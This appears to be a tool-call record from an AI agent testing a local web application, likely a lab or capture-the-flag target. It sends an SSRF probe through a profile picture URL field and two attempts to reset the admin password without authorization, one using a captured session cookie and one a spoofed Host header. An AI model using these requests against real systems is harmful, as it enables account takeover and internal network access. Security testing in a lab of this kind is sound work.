# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_fetch_login","params":{"form":{"email":"p@example.com","first_name":"P","last_name":"W","profile_picture_url":"http://127.0.0.1:32933/login"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InB3bmVyMDEifQ.aw49FQ.irRes86EuhsMrcTeJwnyxbhzK9A"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/profile"},"reason":"测试 profile_picture_url 是否能成功拉取内部非图片页面，区分“URL 被拦截”还是“只校验图片”","tool_name":"do_http_request"},{"identifier":"reset_with_session","params":{"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InB3bmVyMDEifQ.aw49FQ.irRes86EuhsMrcTeJwnyxbhzK9A"},"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/reset_password?username=admin\u0026newpassword=NewAdmin123!"},"reason":"带已登录 session 访问 reset_password，检查是否还需要认证","tool_name":"do_http_request"},{"identifier":"reset_host_localhost","params":{"headers":{"Host":"localhost:32933"},"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/reset_password?username=admin\u0026newpassword=NewAdmin123!"},"reason":"用 Host: localhost 访问 reset_password，检查控件是否基于 Host 判断","tool_name":"do_http_request"}],"identifier":"probe_ssrf_and_access_controls"}
```

